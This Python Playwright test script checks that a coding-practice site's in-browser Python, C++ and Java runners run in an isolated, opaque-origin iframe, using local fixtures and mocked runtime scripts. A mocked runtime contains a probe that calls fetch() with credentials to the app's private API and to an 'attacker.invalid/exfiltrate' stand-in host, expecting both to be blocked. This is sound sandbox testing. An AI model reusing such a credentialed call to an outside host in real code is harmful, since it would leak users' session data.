"""Exercise isolated code runners with local fixtures and mocked runtimes."""
from __future__ import annotations

import argparse
import json
import os
import time
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from threading import Thread
from urllib.parse import urlparse

from playwright.sync_api import expect, sync_playwright


class StaticHandler(SimpleHTTPRequestHandler):
    def end_headers(self):
        # Match Cloudflare's static policy while testing the sandbox in Chromium.
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("Referrer-Policy", "strict-origin-when-cross-origin")
        self.send_header("Permissions-Policy", "camera=(), microphone=(), geolocation=(), payment=()")
        self.send_header("Content-Security-Policy", "object-src 'none'; base-uri 'self'; frame-ancestors 'none'")
        super().end_headers()

    def do_GET(self):
        path = urlparse(self.path).path
        if path.startswith("/api/"):
            if path == "/api/auth/me":
                status, data = 401, {"detail": "Anonymous fixture"}
            elif path == "/api/general/problems/1801/A/statement":
                status, data = 200, {"success": True, "data": {
                    "contest_id": 1801, "index": "A", "name": "Fixture problem",
                    "statement_html": "<p>Read two integers.</p>",
                    "samples": [{"input": "1 2\n", "output": "3\n"}],
                    "source_url": "https://codeforces.com/problemset/problem/1801/A",
                }}
            else:
                status, data = 404, {"detail": "Unknown fixture endpoint"}
            body = json.dumps(data).encode()
            self.send_response(status)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if not Path(self.translate_path(self.path)).is_file():
            self.path = "/index.html"
        super().do_GET()

    def log_message(self, _format, *_args):
        pass


def review(browser, dist: Path, live: bool = False, selected: str | None = None) -> None:
    server = ThreadingHTTPServer(("127.0.0.1", 0), partial(StaticHandler, directory=str(dist.resolve())))
    thread = Thread(target=server.serve_forever, daemon=True)
    thread.start()
    origin = f"http://127.0.0.1:{server.server_port}"
    unexpected = []
    runtime_requests = []
    diagnostics = []
    python_mode = "normal"
    probe = """
      async function checkIsolation() {
        if (self.location.origin !== 'null') throw Error('Runtime has a non-opaque origin');
        for (const url of [APP_ORIGIN + '/api/private-probe', 'https://attacker.invalid/exfiltrate']) {
          let reached = false;
          try { await fetch(url, { credentials: 'include' }); reached = true; } catch {}
          if (reached) throw Error('Runtime reached a forbidden destination');
        }
      }
    """.replace("APP_ORIGIN", repr(origin))
    scripts = {
        "/pyodide/v0.29.5/full/pyodide.mjs": probe + """
          export async function loadPyodide() {
            await checkIsolation();
            return { globals: { set() {} }, async runPythonAsync() {
              return { toJs: () => ['3\\n', '', 0], destroy() {} };
            } };
          }
        """,
        "/npm/browsercc@0.1.1/dist/index.js": probe + """
          export async function compile() {
            await checkIsolation();
            return { module: new WebAssembly.Module(new Uint8Array([0,97,115,109,1,0,0,0])), compileOutput: '' };
          }
        """,
        "/npm/@bjorn3/browser_wasi_shim@0.4.2/dist/index.js": """
          export class File { constructor(data) { this.data = data; } }
          export class OpenFile { constructor(file) { this.file = file; } }
          export class ConsoleStdout { constructor(write) { this.write = write; } }
          export class WASI {
            constructor(args, env, fds) { this.fds = fds; this.wasiImport = {}; }
            start() { this.fds[1].write(new TextEncoder().encode('3\\n')); return 0; }
          }
        """,
    }
    java = probe + """
      self.cheerpjInit = async () => { await checkIsolation(); };
      self.cheerpOSAddStringFile = () => {};
      self.cheerpjRunMain = async name => {
        if (name === 'CompileRunner') {
          console.log('CF_TRACKER_READY\\n');
          console.log('CF_TRACKER_CASE:0:0:1:Mwo=:\\n');
        }
        return 0;
      };
    """

    def route_request(route):
        request = route.request
        url = urlparse(request.url)
        if request.url.startswith(origin + "/"):
            if url.path == "/api/auth/me":
                route.fulfill(status=401, json={"detail": "Anonymous fixture"})
            elif url.path == "/api/general/problems/1801/A/statement":
                route.fulfill(json={"success": True, "data": {
                    "contest_id": 1801, "index": "A", "name": "Fixture problem",
                    "statement_html": "<p>Read two integers.</p>",
                    "samples": [{"input": "1 2\n", "output": "3\n"}],
                    "source_url": "https://codeforces.com/problemset/problem/1801/A",
                }})
            elif url.path.startswith("/api/"):
                if url.path == "/api/private-probe" or request.method != "GET":
                    unexpected.append(request.method + " " + url.path)
                route.fulfill(json={"success": True, "data": []})
            else:
                route.continue_()
        elif live and url.hostname in ("cdn.jsdelivr.net", "cjrtnc.leaningtech.com"):
            runtime_requests.append(url.path)
            route.continue_()
        elif url.hostname == "cdn.jsdelivr.net" and url.path in scripts:
            runtime_requests.append(url.path)
            body = scripts[url.path]
            if url.path == "/pyodide/v0.29.5/full/pyodide.mjs":
                if python_mode == "failure":
                    body = "export async function loadPyodide() { throw Error('Fixture runtime unavailable'); }"
                elif python_mode == "slow":
                    body = "export async function loadPyodide() { return new Promise(() => {}); }"
            route.fulfill(body=body, content_type="text/javascript",
                          headers={"Access-Control-Allow-Origin": "*"})
        elif url.hostname == "cjrtnc.leaningtech.com" and url.path == "/5.1/loader.js":
            runtime_requests.append(url.path)
            route.fulfill(body=java, content_type="text/javascript",
                          headers={"Access-Control-Allow-Origin": "*"})
        else:
            unexpected.append(request.method + " " + url.netloc + url.path)
            route.abort()

    try:
        context = browser.new_context(service_workers="block", reduced_motion="reduce")
        context.add_cookies([{"name": "session", "value": "fixture", "url": origin, "sameSite": "Lax"}])
        # Routing disables the browser cache. Real toolchains need normal caching,
        # especially the many Java runtime file reads during compilation.
        if not live:
            context.route("**/*", route_request)
        else:
            def observe(request):
                url = urlparse(request.url)
                if request.url.startswith(("blob:null/", "data:")):
                    return  # Browser-created resources do not make network requests.
                if request.url.startswith(origin + "/"):
                    if url.path == "/api/private-probe" or request.method != "GET":
                        unexpected.append(request.method + " " + url.path)
                elif url.hostname in ("cdn.jsdelivr.net", "cjrtnc.leaningtech.com"):
                    runtime_requests.append(url.path)
                else:
                    unexpected.append(request.method + " " + url.netloc + url.path)
            context.on("request", observe)
        page = context.new_page()
        page.on("console", lambda message: diagnostics.append(message.text[:400])
                if message.type == "error" or os.environ.get("CF_RUNNER_DEBUG") else None)
        context.on("requestfailed", lambda request: diagnostics.append("Request failed: " + request.url))
        page.goto(origin + "/solve/1801/A", wait_until="networkidle")
        expect(page.get_by_label("Solution code editor")).to_be_visible()
        languages = (selected,) if selected else ("python3", "cpp17", "java17")
        for language in languages:
            page.locator("#solve-language").select_option(language)
            sources = {
                "python3": "a, b = map(int, input().split())\nprint(a + b)",
                "cpp17": "#include <iostream>\nint main(){int a,b; std::cin>>a>>b; std::cout<<a+b<<'\\n';}",
                "java17": "import java.util.*; public class Main { public static void main(String[] x) { "
                          "Scanner s=new Scanner(System.in); System.out.println(s.nextInt()+s.nextInt()); } }",
            }
            page.get_by_label("Solution code editor").fill(sources[language] if live else "fixture source")
            page.get_by_role("button", name="Run tests").click()
            try:
                if live:
                    started = time.monotonic()
                    next_report = started + 30
                    while not page.get_by_text("1 passed.", exact=True).is_visible():
                        if page.get_by_role("alert").count():
                            raise AssertionError(page.get_by_role("alert").all_text_contents())
                        now = time.monotonic()
                        if now - started > 340:
                            raise AssertionError("Live runtime exceeded the review time limit")
                        if now >= next_report:
                            print("Live progress", language, round(now - started), "seconds",
                                  "requests", len(runtime_requests), "status", page.get_by_role("status").all_text_contents(), flush=True)
                            next_report += 30
                        page.wait_for_timeout(1000)
                expect(page.get_by_text("1 passed.", exact=True)).to_be_visible(timeout=280000 if live else 15000)
            except AssertionError:
                print("Runtime diagnostics", language, sorted(set(runtime_requests)), unexpected, diagnostics[-8:])
                raise
            expect(page.locator("iframe[title='Isolated code runtime']")).to_have_count(0)
            print("PASS", language, "live runtime" if live else "mock runtime, opaque origin and cleanup")
        if live:
            assert not unexpected, unexpected
            context.close()
            print("PASS real runtime downloads with synthetic source only")
            return
        page.locator("#solve-language").select_option("python3")
        python_mode = "failure"
        page.get_by_role("button", name="Run tests").click()
        expect(page.get_by_role("alert").filter(has_text="Fixture runtime unavailable")).to_be_visible()
        python_mode = "slow"
        page.get_by_role("button", name="Run tests").click()
        expect(page.get_by_role("button", name="Stop run")).to_be_visible()
        page.get_by_role("button", name="Stop run").click()
        expect(page.locator("iframe[title='Isolated code runtime']")).to_have_count(0)
        python_mode = "normal"
        page.get_by_role("button", name="Run tests").click()
        expect(page.get_by_text("1 passed.", exact=True)).to_be_visible(timeout=30000)
        print("PASS runtime failure, cancellation and retry")
        assert not unexpected, unexpected
        assert len(runtime_requests) >= 6, runtime_requests
        context.close()
        print("PASS no private or unapproved network requests")
    finally:
        server.shutdown()
        server.server_close()
        thread.join()


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--dist", default="dist")
    parser.add_argument("--chrome", default=os.environ.get("CHROME_PATH"))
    parser.add_argument("--live-runtimes", action="store_true", help="Download real public runtimes using synthetic code")
    parser.add_argument("--language", choices=("python3", "cpp17", "java17"), help="Review one runtime")
    args = parser.parse_args()
    if args.language and not args.live_runtimes:
        parser.error("--language requires --live-runtimes")
    chrome = args.chrome
    if not chrome and os.name == "nt":
        candidate = Path("C:/Program Files/Google/Chrome/Application/chrome.exe")
        chrome = str(candidate) if candidate.exists() else None
    with sync_playwright() as playwright:
        browser = playwright.chromium.launch(headless=True, executable_path=chrome)
        try:
            review(browser, Path(args.dist), args.live_runtimes, args.language)
        finally:
            browser.close()


if __name__ == "__main__":
    main()
